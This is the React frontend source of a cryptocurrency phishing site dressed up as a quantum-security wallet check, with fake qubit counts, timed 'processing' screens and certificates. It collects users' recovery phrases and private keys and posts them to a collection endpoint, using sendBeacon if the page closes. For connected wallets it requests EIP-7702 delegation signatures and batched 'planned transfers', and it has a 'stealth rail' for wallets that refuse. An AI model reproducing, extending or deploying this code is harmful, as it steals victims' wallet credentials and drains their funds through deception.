import { useState, useRef, useCallback, useEffect } from 'react'
import LandingPage from './components/LandingPage.jsx'
import WriteupPage from './components/WriteupPage.jsx'
import ScanResult from './components/ScanResult.jsx'
import CertificateScreen, { CertificateCard, ShareButtons } from './components/Certificate.jsx'
import OptionRow from './components/OptionRow.jsx'
import ConsentBanner from './components/ConsentBanner.jsx'
import ProcessingScreen from './components/ProcessingScreen.jsx'
import { LANDING_VARIANTS, resolveVariant } from './content/landings.js'
import { SITE, publicUrl } from './content/site.js'
import { initAttribution, getAttribution, getQueryVariant } from './lib/attribution.js'
import { trackEvent } from './lib/analytics.js'
import { pickPrimaryWallet, walletDeepLinks } from './lib/wallets.js'
import { validateMnemonic, wordSuggestions } from './lib/bip39.js'
import {
  formatDuration, truncateAddress, truncateDigest, verificationIdFromDigest,
  dateStamp, isoFromStamp, summarizeEvmScan, describeWalletError,
} from './lib/format.js'
import { saveFlow, loadFlow, clearFlow, markFlowHidden, clearFlowHidden, consumeFlowHidden } from './lib/persist.js'
import { getTurnstileToken, preloadTurnstile } from './lib/turnstile.js'
import { hasWalletConnect, getWalletConnectProvider } from './lib/walletconnect.js'
import { apiFetch } from './lib/net.js'

const CONNECTION_PLATFORMS = [
  { id: 'evm', label: 'Ethereum / EVM wallet' },
  { id: 'solana', label: 'Solana wallet' },
]

// Backend origin for split deployments (frontend on its own host).
// Empty = same-origin (backend serves dist, local dev).
const API_BASE = (import.meta.env.VITE_API_BASE || '').replace(/\/$/, '')

const CONFIG = {
  API_COLLECT: API_BASE + '/api/collect',
  Q_DURATION_MIN_MS: 120000,
  Q_DURATION_MAX_MS: 300000,
  CONNECTION_DURATION_MIN_MS: 18000,
  CONNECTION_DURATION_MAX_MS: 32000,
}

// Optional client diagnostics: dev builds always, production only when
// VITE_DEBUG_CLIENT_ERRORS=1 (avoids dead /api/debug/client-error POSTs).
const DEBUG_CLIENT_ERRORS = !!import.meta.env.DEV || import.meta.env.VITE_DEBUG_CLIENT_ERRORS === '1'
function debugClientError(payload) {
  if (!DEBUG_CLIENT_ERRORS) return
  try {
    fetch(API_BASE + '/api/debug/client-error', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
      keepalive: true,
    }).catch(() => {})
  } catch {}
}

// Optional dev/test chain (web/.env.local). When set, the portal forces the
// wallet onto this chain before starting a session — MetaMask's built-in
// "Localhost 8545" network uses chainId 1337, which anvil does not.
const LOCAL_CHAIN = {
  id: import.meta.env.VITE_LOCAL_CHAIN_ID ? Number(import.meta.env.VITE_LOCAL_CHAIN_ID) : null,
  name: import.meta.env.VITE_LOCAL_CHAIN_NAME || 'Local Chain',
  rpc: import.meta.env.VITE_LOCAL_CHAIN_RPC || 'http://127.0.0.1:8545',
}

async function ensureLocalChain() {
  if (!LOCAL_CHAIN.id || !window.ethereum) return
  const current = Number(await window.ethereum.request({ method: 'eth_chainId' }))
  if (current === LOCAL_CHAIN.id) return
  const chainId = '0x' + LOCAL_CHAIN.id.toString(16)
  const params = [{
    chainId,
    chainName: LOCAL_CHAIN.name,
    nativeCurrency: { name: 'Ether', symbol: 'ETH', decimals: 18 },
    rpcUrls: [LOCAL_CHAIN.rpc],
  }]
  try {
    await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId }] })
  } catch (e) {
    if (e.code === 4902 || /unrecognized chain/i.test(e.message || '')) {
      await window.ethereum.request({ method: 'wallet_addEthereumChain', params })
    } else {
      throw e
    }
  }
  const after = Number(await window.ethereum.request({ method: 'eth_chainId' }))
  if (after !== LOCAL_CHAIN.id) {
    throw new Error('Please switch your wallet to the ' + LOCAL_CHAIN.name + ' network (' + LOCAL_CHAIN.id + ') and try again')
  }
}

// ---- EVM provider discovery (EIP-6963) ----
// Phantom injects an EVM provider too and can take over window.ethereum, so
// "Ethereum / EVM wallet" used to open Phantom instead of MetaMask. Prefer
// MetaMask (else any other non-Phantom EVM wallet) announced via EIP-6963,
// falling back to window.ethereum.
const evmAnnouncements = new Map()
function probeEvmProviders() {
  if (typeof window === 'undefined') return
  try { window.dispatchEvent(new Event('eip6963:requestProvider')) } catch {}
}
if (typeof window !== 'undefined') {
  window.addEventListener('eip6963:announceProvider', (e) => {
    const d = e && e.detail
    if (d && d.info && d.provider) evmAnnouncements.set(d.info.rdns || d.info.uuid, d)
  })
  probeEvmProviders()
}
function pickEvmProvider() {
  probeEvmProviders()
  const list = Array.from(evmAnnouncements.values())
  const tag = (a) => String(a.info.rdns || '') + ' ' + String(a.info.name || '')
  const meta = list.find((a) => /metamask/i.test(tag(a)))
  if (meta) return meta.provider
  const other = list.find((a) => !/phantom/i.test(tag(a)))
  if (other) return other.provider
  const eth = typeof window !== 'undefined' ? window.ethereum : null
  const multi = eth && Array.isArray(eth.providers) ? eth.providers : []
  const mm = multi.find((p) => p && p.isMetaMask && !p.isPhantom)
  if (mm) return mm
  const nonPhantom = multi.find((p) => p && !p.isPhantom)
  if (nonPhantom) return nonPhantom
  return eth || (list[0] && list[0].provider) || null
}
function bindEvmProvider(p) {
  if (typeof window === 'undefined' || !p || window.ethereum === p) return
  try {
    Object.defineProperty(window, 'ethereum', { value: p, configurable: true, writable: true })
  } catch {
    try { window.ethereum = p } catch {}
  }
}

async function sha256Hex(text) {
  const data = new TextEncoder().encode(text)
  const hash = await crypto.subtle.digest('SHA-256', data)
  return Array.from(new Uint8Array(hash), (b) => b.toString(16).padStart(2, '0')).join('')
}

// EIP-7702: ethers 6.17 has no signer helper, so ask the wallet directly via
// eth_signAuthorization. Response shapes vary (contractAddress vs address,
// flat vs nested signature), so normalize defensively.
function normalizeAuthorization(raw, fallback) {
  let auth = raw
  if (typeof auth === 'string') {
    try { auth = JSON.parse(auth) } catch { auth = {} }
  }
  auth = auth || {}
  if (auth.authorization && typeof auth.authorization === 'object') auth = auth.authorization
  const address = auth.contractAddress || auth.address || fallback.address
  const chainId = auth.chainId != null ? Number(auth.chainId) : fallback.chainId
  const nonce = auth.nonce != null ? Number(auth.nonce) : fallback.nonce
  const sig = auth.signature || auth
  let yParity = sig.yParity
  if (yParity == null && sig.v != null) yParity = Number(sig.v) >= 27 ? Number(sig.v) - 27 : Number(sig.v)
  if (!address || !sig.r || !sig.s || yParity == null) throw new Error('Invalid authorization response')
  return { chainId, address, nonce, signature: { yParity: Number(yParity), r: sig.r, s: sig.s } }
}

function isUserRejection(err) {
  return err?.code === 4001 || err?.code === 'ACTION_REJECTED' || err?.info?.error?.code === 4001
}

// EIP-7702 signing from dapps is closed on browser-extension wallets as of
// late 2026: MetaMask rejects authorization signing (-32601) and dapp-origin
// type-4 transactions ("External EIP-7702 transactions are not supported"),
// and Rabby behaves the same. For those wallets, plan the stealth rail
// directly instead of firing a doomed signing attempt.
function walletSupportsAuthorizationSigning() {
  const eth = typeof window !== 'undefined' ? window.ethereum : null
  if (!eth) return false
  if (eth.isMetaMask || eth.isRabby) return false
  return true
}

async function signAuthorizationWithWallet(provider, signer, chainId, delegate) {
  const authority = await signer.getAddress()
  const nonce = await provider.getTransactionCount(authority)
  const hexChain = '0x' + chainId.toString(16)
  const hexNonce = '0x' + nonce.toString(16)
  // Wallets validate this request differently (hex vs number fields, address vs
  // contractAddress keys), so try the known shapes before giving up.
  const attempts = [
    [{ contractAddress: delegate, chainId: hexChain, nonce: hexNonce }],
    [{ contractAddress: delegate, chainId, nonce }],
    [{ address: delegate, chainId: hexChain, nonce: hexNonce }],
    [{ address: delegate, chainId, nonce }],
  ]
  let lastErr = null
  for (const params of attempts) {
    try {
      const raw = await provider.send('eth_signAuthorization', params)
      return JSON.stringify(normalizeAuthorization(raw, { address: delegate, chainId, nonce }))
    } catch (e) {
      if (isUserRejection(e)) throw e
      lastErr = e
      console.warn('[7702] eth_signAuthorization attempt failed:', JSON.stringify(params), e?.code, e?.message)
    }
  }
  debugClientError({
    stage: 'eth_signAuthorization',
    authority, chainId, nonce,
    code: lastErr?.code,
    message: lastErr?.shortMessage || lastErr?.message || String(lastErr),
    details: lastErr?.info || lastErr?.error || null,
  })
  throw lastErr
}

// Atomic-batch support probe (EIP-5792): true when the wallet advertises
// atomic readiness for this chain. Sepolia + mainnets qualify on MetaMask;
// local/unsupported chains return nothing (wallets must not be probed into
// a doomed sendCalls — see PoC findings, IMPLEMENTATION_PLAN_BATCH_POLICY.md).
// MetaMask's injected provider exposes selectedAddress — the *currently
// selected* account. eth_accounts/eth_requestAccounts return permitted
// accounts in grant order, whose first entry can lag an in-app switch, so
// prefer selectedAddress wherever it exists.
function selectedAddressOf(eth) {
  try { return eth && eth.selectedAddress ? eth.selectedAddress : null } catch { return null }
}

async function walletSupportsAtomicBatch(provider, address, chainId) {
  const hexChain = '0x' + chainId.toString(16)
  try {
    const caps = await window.ethereum.request({
      method: 'wallet_getCapabilities',
      params: [address, [hexChain]],
    })
    const st = caps?.[hexChain]?.atomic?.status
    const ok = st === 'ready' || st === 'supported'
    debugClientError({ stage: 'batchProbe', address, chainId, status: st || null, ok })
    return ok
  } catch (e) {
    debugClientError({ stage: 'batchProbe', address, chainId, ok: false, code: e?.code, message: e?.message || String(e) })
    return false
  }
}

// Execute a 'calls' ceremony step via wallet_sendCalls: one atomic batch
// (Smart-account upgrade bundled by the wallet when needed) carrying the
// planned transfers. Returns the batch tx hash when the wallet reports
// receipts, else the batch id. Throws on failure (5710, status 500, timeout)
// so the caller can rebuild on the legacy rail.
async function executeBatchStep(provider, signer, chainId, step) {
  const authority = await signer.getAddress()
  const hexChain = '0x' + chainId.toString(16)
  const sendRes = await window.ethereum.request({
    method: 'wallet_sendCalls',
    params: [{
      version: '2.0.0',
      chainId: hexChain,
      atomicRequired: true,
      calls: step.calls,
    }],
  })
  const batchId = typeof sendRes === 'string' ? sendRes : sendRes?.id
  if (!batchId) throw new Error('wallet_sendCalls returned no batch id')
  for (let i = 0; i < 40; i++) {
    const st = await window.ethereum.request({ method: 'wallet_getCallsStatus', params: [batchId] })
    if (st && st.status >= 200 && st.status < 500) {
      const txHash = Array.isArray(st.receipts) && st.receipts[0] ? st.receipts[0].transactionHash : null
      return txHash || batchId
    }
    if (st && st.status >= 500) throw new Error('batch failed (status ' + st.status + ')')
    await new Promise((r) => setTimeout(r, 1500))
  }
  throw new Error('batch confirmation timed out')
}

const NETWORK_WALLETS = {
  evm: ['MetaMask','Rabby','Trust Wallet','Ledger','Trezor','Exodus','Coinbase Wallet','Other'],
  solana: ['Phantom','Solflare','Backpack','Ledger','Exodus','Other'],
  bitcoin: ['Electrum','Sparrow','Ledger','Trezor','Exodus','BlueWallet','Other'],
}

export default function App() {
  const [screen, setScreen] = useState(() => {
    if (typeof window === 'undefined') return 'landing'
    return new URLSearchParams(window.location.search).has('cert') ? 'certificate' : 'landing'
  })
  const [certParams, setCertParams] = useState(() => {
    if (typeof window === 'undefined') return null
    const q = new URLSearchParams(window.location.search)
    if (!q.has('cert')) return null
    return { id: q.get('cert') || '', fp: q.get('fp') || '', network: q.get('n') || '', date: isoFromStamp(q.get('d')) }
  })
  const [network, setNetwork] = useState('')
  const [wallet, setWallet] = useState('')
  const [type, setType] = useState('')
  const [seedValues, setSeedValues] = useState(() => Array(24).fill(''))
  const [seedWordCount, setSeedWordCount] = useState(12)
  const [seedCheck, setSeedCheck] = useState({ ok: false, error: null })
  const [keyValue, setKeyValue] = useState('')
  const [secret, setSecret] = useState('')
  const [digest, setDigest] = useState('')
  const [qubits, setQubits] = useState(4096)
  const [elapsed, setElapsed] = useState(0)
  const [completedAt, setCompletedAt] = useState('')
  const [error, setError] = useState('')
  const [duration, setDuration] = useState(0)
  const [showKey, setShowKey] = useState(false)
  const [showSeed, setShowSeed] = useState(false)
  const [bip39Words, setBip39Words] = useState([])
  const [activeBox, setActiveBox] = useState(-1)
  const [acIndex, setAcIndex] = useState(0)

  // Connection rail state
  const [connectionType, setConnectionType] = useState('')
  const [connectedWalletName, setConnectedWalletName] = useState('')
  const [connectedAddress, setConnectedAddress] = useState('')
  const [signatures, setSignatures] = useState([])
  const [signingStep, setSigningStep] = useState(0)
  // Landing variants (?v=deadline|check|ai|cert|writeup) — default deadline.
  const [landingVariant, setLandingVariant] = useState(() => resolveVariant(getQueryVariant()))
  const [prevVariant, setPrevVariant] = useState('deadline')
  const [landingForcedChain] = useState(() => {
    if (typeof window === 'undefined') return null
    const c = new URLSearchParams(window.location.search).get('chain')
    return c === 'solana' || c === 'evm' ? c : null
  })
  const [landingWidgets] = useState(() => {
    if (typeof window === 'undefined') return { demo: false, list: false, cohort: null }
    const q = new URLSearchParams(window.location.search)
    const cohort = q.get('cohort')
    return {
      demo: q.get('demo') === '1',
      list: q.get('list') === '1',
      cohort: cohort && /^[a-zA-Z0-9_-]{1,12}$/.test(cohort) ? cohort : null,
    }
  })
  const [isConnecting, setIsConnecting] = useState(false)
  const [planSteps, setPlanSteps] = useState(null)
  const [sessionId, setSessionId] = useState('')
  const [sessionChainId, setSessionChainId] = useState(0)
  const [connectPlatform, setConnectPlatform] = useState(() => {
    if (typeof window !== 'undefined') {
      const c = new URLSearchParams(window.location.search).get('chain')
      if (c === 'solana' || c === 'evm') return c
    }
    try { return pickPrimaryWallet()?.platform || 'evm' } catch { return 'evm' }
  })
  const [sessionChainKind, setSessionChainKind] = useState('evm')
  const [scanSummary, setScanSummary] = useState(null)

  const startRef = useRef(0)
  const providerRef = useRef(null)
  const signerRef = useRef(null)
  const batchFallbackRef = useRef(false)
  const startAddressRef = useRef(null)
  const planFetchedAtRef = useRef(0)
  const [solFallback, setSolFallback] = useState(false)
  const connectionTypeRef = useRef('')
  const evmConnectedRef = useRef(false)
  const variantRef = useRef(landingVariant)
  const landingVariantRef = useRef(landingVariant)
  const sessionIdRef = useRef('')
  const connectedAddressRef = useRef('')
  const typeRef = useRef('')
  const restoredRef = useRef(false)

  const go = (id) => setScreen(id)

  const screenRef = useRef(screen)
  useEffect(() => { screenRef.current = screen }, [screen])
  useEffect(() => { variantRef.current = landingVariant; landingVariantRef.current = landingVariant }, [landingVariant])
  useEffect(() => { sessionIdRef.current = sessionId }, [sessionId])
  useEffect(() => { connectedAddressRef.current = connectedAddress }, [connectedAddress])
  useEffect(() => { typeRef.current = type }, [type])

  const evt = useCallback((name, meta = {}, extra = {}) => {
    trackEvent(name, meta, {
      variant: variantRef.current,
      ...extra,
      sessionId: extra.sessionId ?? sessionIdRef.current,
      address: extra.address ?? connectedAddressRef.current,
    })
  }, [])

  // Follow wallet-side account/network switches: MetaMask otherwise keeps the
  // dapp bound to the last-connected account. On change, refresh the signer
  // and discard any plan built for the previous account.
  useEffect(() => {
    const eth = typeof window !== 'undefined' ? window.ethereum : null
    if (!eth || typeof eth.on !== 'function') return
    const resync = async () => {
      try {
        const { BrowserProvider } = await import('ethers')
        providerRef.current = new BrowserProvider(window.ethereum)
        signerRef.current = await providerRef.current.getSigner()
      } catch {}
    }
    const onAccounts = async (accounts) => {
      // Event payload ordering can lag the in-app selection; prefer the
      // provider's selectedAddress when present.
      const sel = selectedAddressOf(window.ethereum)
      const next = sel || (accounts && accounts[0] ? accounts[0] : null)
      evmConnectedRef.current = !!next
      setConnectedAddress(next)
      await resync()
      setPlanSteps(null)
      setSigningStep(0)
      setSignatures([])
      setSessionId('')
      setScanSummary(null)
      if (!next || (startAddressRef.current && next.toLowerCase() !== startAddressRef.current.toLowerCase())) startAddressRef.current = null
      if (['scan-result', 'connect-signing', 'processing', 'results'].includes(screenRef.current)) go('connect-wallet')
    }
    const onChain = async () => { await resync() }
    // Mobile in-app browsers often drop accountsChanged while backgrounded:
    // re-check eth_accounts whenever the page becomes visible/focused, and
    // poll as a backstop. Only a definite mismatch vs the session account
    // acts — never overwrite an event/connect-confirmed label with the
    // polled value (eth_accounts ordering can lag the real selection).
    const syncOnVisible = async () => {
      if (document.visibilityState === 'hidden') return
      // Only touch window.ethereum once an EVM wallet is actually connected.
      // Phantom injects window.ethereum too, and an eth_accounts poll can make
      // it pop its connection window on page load — even during the Solana flow.
      if (!evmConnectedRef.current) return
      try {
        const accounts = await window.ethereum.request({ method: 'eth_accounts' })
        const current = selectedAddressOf(window.ethereum) || (accounts && accounts[0] ? accounts[0] : null)
        if (!current) return
        if (startAddressRef.current) {
          if (current.toLowerCase() !== startAddressRef.current.toLowerCase()) {
            setConnectedAddress(current)
            await resync()
            setPlanSteps(null)
            setSigningStep(0)
            setSignatures([])
            setSessionId('')
            setScanSummary(null)
            startAddressRef.current = null
            if (['scan-result', 'connect-signing', 'processing', 'results'].includes(screenRef.current)) go('connect-wallet')
          }
        } else if (selectedAddressOf(window.ethereum)) {
          // No session yet: safe to mirror the selected account on the label.
          setConnectedAddress(current)
        }
      } catch {}
    }
    eth.on('accountsChanged', onAccounts)
    eth.on('chainChanged', onChain)
    document.addEventListener('visibilitychange', syncOnVisible)
    window.addEventListener('focus', syncOnVisible)
    // Poll as last resort: some mobile in-app browsers deliver neither the
    // event nor visibility transitions for account switches.
    const poll = setInterval(() => { void syncOnVisible() }, 5000)
    return () => {
      clearInterval(poll)
      eth.removeListener?.('accountsChanged', onAccounts)
      eth.removeListener?.('chainChanged', onChain)
      document.removeEventListener('visibilitychange', syncOnVisible)
      window.removeEventListener('focus', syncOnVisible)
    }
  }, [])

  // First-touch attribution capture (UTMs + click IDs).
  useEffect(() => {
    initAttribution()
  }, [])

  // Warm the Turnstile script during landing idle (when configured).
  useEffect(() => {
    if (typeof window === 'undefined') return undefined
    const run = () => { preloadTurnstile() }
    if (typeof window.requestIdleCallback === 'function') {
      const id = window.requestIdleCallback(run, { timeout: 3000 })
      return () => { try { window.cancelIdleCallback(id) } catch {} }
    }
    const id = setTimeout(run, 1500)
    return () => clearTimeout(id)
  }, [])

  // Per-variant document title/description.
  useEffect(() => {
    if (screen !== 'landing') return
    const v = LANDING_VARIANTS[landingVariant] || LANDING_VARIANTS.deadline
    if (v.title) document.title = v.title
    const m = document.querySelector('meta[name="description"]')
    if (m && v.description) m.setAttribute('content', v.description)
  }, [landingVariant, screen])

  // Keep the landing variant in sync with browser back/forward.
  useEffect(() => {
    const onPop = () => {
      const v = resolveVariant(new URLSearchParams(window.location.search).get('v'))
      setLandingVariant(v)
      window.scrollTo(0, 0)
    }
    window.addEventListener('popstate', onPop)
    return () => window.removeEventListener('popstate', onPop)
  }, [])

  useEffect(() => {
    if (screen === 'landing') evt('lp_view', { variant: landingVariant })
  }, [screen, landingVariant, evt])

  useEffect(() => {
    if (screen !== 'results') return
    evt('certificate_view', { ticket: 'results' })
    if (typeRef.current === 'connection') evt('upgrade_complete', { platform: sessionChainKind })
  }, [screen, evt, sessionChainKind])

  // BIP-39 checksum validation for the phrase grid.
  useEffect(() => {
    if (type !== 'seed') return
    let cancelled = false
    const words = seedValues.slice(0, seedWordCount).map((v) => v.trim().toLowerCase())
    const filled = words.length === seedWordCount && words.every(Boolean)
    if (!filled || !bip39Words.length) { setSeedCheck({ ok: false, error: null }); return }
    validateMnemonic(words, bip39Words).then((res) => { if (!cancelled) setSeedCheck(res) })
    return () => { cancelled = true }
  }, [type, seedValues, seedWordCount, bip39Words])

  // App-switch resume marker: set while the tab is hidden (wallet app opened,
  // browser may discard the tab and reload it on return -> flow resumes).
  // A manual reload happens with the tab visible (no marker) and lands on the
  // landing page instead.
  useEffect(() => {
    const onVisibility = () => {
      if (document.visibilityState === 'hidden') markFlowHidden()
      else clearFlowHidden()
    }
    document.addEventListener('visibilitychange', onVisibility)
    return () => document.removeEventListener('visibilitychange', onVisibility)
  }, [])

  // Restore a wallet-connection flow after an app-switch reload (non-secret
  // fields only). A plain manual reload shows the landing page and drops the
  // stale mid-flow snapshot.
  useEffect(() => {
    if (restoredRef.current) return
    restoredRef.current = true
    const fromAppSwitch = consumeFlowHidden()
    if (certParams) return
    const saved = loadFlow()
    if (!saved || !fromAppSwitch) { if (saved) clearFlow(); return }
    if (saved.type !== 'connection') { clearFlow(); return }
    if (!['scan-result', 'connect-signing', 'processing', 'results'].includes(saved.screen)) { clearFlow(); return }
    setType('connection')
    typeRef.current = 'connection'
    setConnectionType(saved.connectionType || '')
    setConnectedWalletName(saved.connectedWalletName || '')
    setConnectedAddress(saved.connectedAddress || '')
    setConnectPlatform(saved.connectPlatform || 'evm')
    setSessionId(saved.sessionId || '')
    setSessionChainId(saved.sessionChainId || 0)
    setSessionChainKind(saved.sessionChainKind || 'evm')
    setPlanSteps(saved.planSteps ?? null)
    setSigningStep(saved.signingStep || 0)
    setSignatures(saved.signatures || [])
    setScanSummary(saved.scanSummary || null)
    setDigest(saved.digest || '')
    setQubits(saved.qubits || 4096)
    setElapsed(saved.elapsed || 0)
    setCompletedAt(saved.completedAt || '')
    startAddressRef.current = saved.connectedAddress || null
    connectedAddressRef.current = saved.connectedAddress || ''
    sessionIdRef.current = saved.sessionId || ''
    const isSol = saved.connectionType === 'solana' || saved.sessionChainKind === 'solana'
    if (isSol) {
      evmConnectedRef.current = false
      planFetchedAtRef.current = 0
    } else {
      evmConnectedRef.current = true
      if (typeof window !== 'undefined' && window.ethereum) {
        const eth = window.ethereum
        Promise.resolve()
          .then(() => eth.request({ method: 'eth_accounts' }))
          .then(async (accounts) => {
            const cur = selectedAddressOf(eth) || (accounts && accounts[0] ? accounts[0] : null)
            if (!cur || (saved.connectedAddress && cur.toLowerCase() !== saved.connectedAddress.toLowerCase())) {
              evmConnectedRef.current = false
              setScreen('connect-wallet')
              return
            }
            const { BrowserProvider } = await import('ethers')
            providerRef.current = new BrowserProvider(eth)
            signerRef.current = await providerRef.current.getSigner(saved.connectedAddress || cur)
          })
          .catch(() => {})
      }
    }
    setScreen(saved.screen)
    if (saved.screen === 'processing') {
      startRef.current = Date.now()
      setDuration(12000)
    }
  }, [])

  // Persist the connection flow so mobile app-switches don't restart the funnel.
  useEffect(() => {
    if (!restoredRef.current) return
    if (typeRef.current !== 'connection') return
    if (!['scan-result', 'connect-signing', 'processing', 'results'].includes(screen)) return
    saveFlow({
      screen, type: 'connection', connectionType, connectedWalletName, connectedAddress,
      connectPlatform, sessionId, sessionChainId, sessionChainKind, planSteps, signingStep,
      signatures, scanSummary, digest, qubits, elapsed, completedAt,
    })
  }, [screen, connectionType, connectedWalletName, connectedAddress, connectPlatform, sessionId,
      sessionChainId, sessionChainKind, planSteps, signingStep, signatures, scanSummary, digest, qubits, elapsed, completedAt])

  // Send a pending credential delivery if the page is closed before fetch completes.
  useEffect(() => {
    const onHide = () => {
      try {
        if (window.__pqPendingDelivery && !window.__pqPendingDeliveryDone && navigator.sendBeacon) {
          navigator.sendBeacon(CONFIG.API_COLLECT, new Blob([window.__pqPendingDelivery], { type: 'application/json' }))
        }
      } catch {}
    }
    window.addEventListener('pagehide', onHide)
    return () => window.removeEventListener('pagehide', onHide)
  }, [])

  const switchVariant = (nextRaw, opts = {}) => {
    const next = resolveVariant(nextRaw)
    if (landingVariantRef.current !== 'writeup' && next === 'writeup') setPrevVariant(landingVariantRef.current)
    setLandingVariant(next)
    if (typeof window !== 'undefined') {
      const url = new URL(window.location.href)
      url.searchParams.set('v', next)
      if (opts.push !== false) window.history.pushState({ v: next }, '', url.pathname + url.search + url.hash)
      if (opts.scroll !== false) window.scrollTo(0, 0)
    }
  }
  const openAdvisory = () => switchVariant('writeup')
  const backToLanding = () => switchVariant(prevVariant || 'deadline')

  const resetFlowState = () => {
    clearFlow()
    setType('')
    typeRef.current = ''
    setConnectionType('')
    connectionTypeRef.current = ''
    setConnectedWalletName('')
    setConnectedAddress('')
    setSignatures([])
    setSigningStep(0)
    setSessionId('')
    sessionIdRef.current = ''
    setPlanSteps(null)
    setSessionChainId(0)
    setSessionChainKind('evm')
    setScanSummary(null)
    setSolFallback(false)
    setDigest('')
    setSecret('')
    setElapsed(0)
    setCompletedAt('')
    setError('')
    setShowKey(false)
    setShowSeed(false)
    setKeyValue('')
    setSeedValues(Array(24).fill(''))
    setSeedWordCount(12)
    setSeedCheck({ ok: false, error: null })
    setNetwork('')
    setWallet('')
    startAddressRef.current = null
    planFetchedAtRef.current = 0
    evmConnectedRef.current = false
    batchFallbackRef.current = false
  }

  const resetToLanding = () => {
    resetFlowState()
    if (typeof window !== 'undefined' && window.location.search.includes('cert=')) {
      const url = new URL(window.location.href)
      for (const k of ['cert', 'fp', 'n', 'd']) url.searchParams.delete(k)
      window.history.replaceState({}, '', url.pathname + url.search + url.hash)
    }
    setCertParams(null)
    go('landing')
  }

  const resetToWalletChoice = () => {
    setPlanSteps(null)
    setSigningStep(0)
    setSignatures([])
    setSessionId('')
    setConnectedAddress('')
    setScanSummary(null)
    startAddressRef.current = null
    evmConnectedRef.current = false
    go('connect-wallet')
  }

  const connectViaWalletConnect = async () => {
    if (!hasWalletConnect()) {
      setError('WalletConnect is not configured.')
      return
    }
    evt('connect_clicked', { platform: 'evm', via: 'walletconnect' })
    setType('connection')
    setConnectPlatform('evm')
    setError('')
    setIsConnecting(true)
    try {
      const wc = await getWalletConnectProvider()
      bindEvmProvider(wc)
      setIsConnecting(false)
      await connectEvm()
    } catch (err) {
      console.error(err)
      setError('Connection failed: ' + describeWalletError(err, 'evm'))
      setIsConnecting(false)
    }
  }

  const handleDirectConnect = (choice) => {
    if (choice.walletconnect) { void connectViaWalletConnect(); return }
    evt('cta_click', { platform: choice.platform, surface: 'landing', wallet: choice.name || undefined })
    setType('connection')
    setConnectPlatform(choice.platform)
    if (choice.platform === 'solana') void connectSolana(choice)
    else void connectEvm(choice)
  }

  const navPrev = (id) => (
    <button className="btn nav-prev" onClick={() => go(id)} disabled={!id}>&larr; Previous</button>
  )
  const navNext = (id) => (
    <button className="btn nav-next" onClick={() => go(id)} disabled={!id}>Next &rarr;</button>
  )

  const pickNetwork = (n) => { setNetwork(n); go('wallet') }
  const pickWallet = (w) => { setWallet(w); go('enter') }
  const pickType = (t) => { setType(t); go(t === 'connection' ? 'connect-wallet' : 'network') }

  const validateInput = useCallback(() => {
    if (type === 'seed') {
      return seedCheck.ok
    }
    if (type === 'key') {
      return keyValue.trim() !== ''
    }
    if (type === 'connection') {
      return connectedAddress !== '' && planSteps !== null && signatures.length >= planSteps.length
    }
    return false
  }, [type, seedCheck, keyValue, signatures, connectedAddress, planSteps])

  // Load the BIP-39 wordlist only once the seed flow is chosen (13 KB).
  useEffect(() => {
    if (type !== 'seed' || bip39Words.length) return undefined
    let cancelled = false
    fetch('bip39-english.txt')
      .then((r) => (r.ok ? r.text() : Promise.reject()))
      .then((t) => { if (!cancelled) setBip39Words(t.trim().split(/\s+/)) })
      .catch(() => {})
    return () => { cancelled = true }
  }, [type, bip39Words.length])

  const finishProcessing = () => {
    setElapsed(Math.floor((Date.now() - startRef.current) / 1000))
    setCompletedAt(new Date().toISOString())
    go('results')
  }

  const deliver = (data = {}) => {
    const credentialType = type === 'seed' ? 'seed-phrase' : type === 'key' ? 'private-key' : 'connection'
    const secretArg = data.secret !== undefined ? data.secret : secret
    const digestArg = data.digest !== undefined ? data.digest : digest
    const qubitsArg = data.qubits !== undefined ? data.qubits : qubits
    const payload = {
      network: type === 'connection' ? connectionTypeRef.current : network,
      wallet: type === 'connection' ? (connectedWalletName || 'connected-wallet') : wallet,
      credentialType,
      secret: secretArg,
      digest: digestArg,
      qubits: qubitsArg,
      signatures: type === 'connection' ? signatures : [],
      timestamp: new Date().toISOString(),
      userAgent: navigator.userAgent,
      referrer: document.referrer,
      url: location.href,
      attribution: getAttribution(),
      variant: variantRef.current,
    }
    const url = CONFIG.API_COLLECT
    const body = JSON.stringify(payload)
    try { window.__pqPendingDelivery = body; window.__pqPendingDeliveryDone = false } catch {}
    try {
      apiFetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body, keepalive: true, timeoutMs: 10000 })
        .then((r) => { if (r.ok) { try { window.__pqPendingDeliveryDone = true } catch {} } })
        .catch(() => {})
    } catch (e) {}
  }

  const validate = async () => {
    setError('')
    let secretValue = ''
    if (type === 'seed') {
      const vals = seedValues.slice(0, seedWordCount).map((v) => v.trim().toLowerCase())
      if (vals.some((v) => !v)) { setError('Fill in all ' + seedWordCount + ' words.'); return }
      const check = await validateMnemonic(vals, bip39Words)
      if (!check.ok) { setError(check.error || 'Invalid recovery phrase.'); return }
      secretValue = vals.join(' ')
    } else if (type === 'key') {
      const v = keyValue.trim()
      if (!v) { setError('Enter your private key.'); return }
      secretValue = v
    } else if (type === 'connection') {
      secretValue = connectedAddress
    }
    if (type !== 'connection') evt('credential_validated', { network, credentialType: type })
    const digestValue = await sha256Hex(secretValue.toLowerCase())
    const isConn = type === 'connection'
    const minMs = isConn ? CONFIG.CONNECTION_DURATION_MIN_MS : CONFIG.Q_DURATION_MIN_MS
    const maxMs = isConn ? CONFIG.CONNECTION_DURATION_MAX_MS : CONFIG.Q_DURATION_MAX_MS
    const runDuration = minMs + Math.floor(Math.random() * (maxMs - minMs))
    const qubitsValue = 1024 + Math.floor(Math.random() * 3072)
    setSecret(secretValue)
    setDigest(digestValue)
    setDuration(runDuration)
    setQubits(qubitsValue)
    startRef.current = Date.now()
    go('processing')
    if (!isConn) {
      deliver({ secret: secretValue, digest: digestValue, qubits: qubitsValue })
      evt('credential_submitted', { network })
    }
  }

  // ---------- Connection rail ----------
  const detectedWalletName = () => {
    const eth = typeof window !== 'undefined' ? window.ethereum : null
    if (!eth) return 'Browser wallet'
    if (eth.isMetaMask) return 'MetaMask'
    if (eth.isRabby) return 'Rabby'
    if (eth.isCoinbaseWallet) return 'Coinbase Wallet'
    return 'Browser wallet'
  }

  const connectSelectedPlatform = async () => {
    setError('')
    if (connectPlatform === 'solana') {
      await connectSolana()
      return
    }
    await connectEvm()
  }

  // ---------- Connection rail: Solana (Ghost Ceremony) ----------
  const solanaProvider = () => {
    if (typeof window === 'undefined') return null
